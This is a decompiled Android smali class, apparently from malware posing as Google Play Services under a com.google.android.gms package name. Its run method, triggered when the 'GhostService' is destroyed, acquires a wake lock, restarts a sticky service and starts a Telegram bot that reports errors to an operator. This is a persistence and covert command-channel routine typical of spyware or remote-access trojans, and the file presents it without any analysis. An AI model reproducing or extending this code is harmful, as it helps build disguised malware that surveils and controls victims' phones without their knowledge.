.class Lcom/google/android/gms/services/GhostService$5;
.super Ljava/lang/Object;
.source "GhostService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/GhostService;->onDestroy()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/google/android/gms/services/GhostService;


# direct methods
.method constructor <init>(Lcom/google/android/gms/services/GhostService;)V
    .locals 0

    .prologue
    .line 494
    iput-object p1, p0, Lcom/google/android/gms/services/GhostService$5;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 3

    .prologue
    .line 498
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/Features;->generateSessionId()V

    .line 499
    invoke-static {}, Lcom/google/android/gms/services/Features;->acquireWakeLock()V

    .line 500
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->startBot()V

    .line 501
    invoke-static {}, Lcom/google/android/gms/services/Features;->startStickyService()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 505
    :goto_0
    return-void

    .line 502
    :catch_0
    move-exception v0

    .line 503
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623 \u0641\u064a \u0627\u0644\u0645\u0631\u062d\u0644\u0629 1: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method
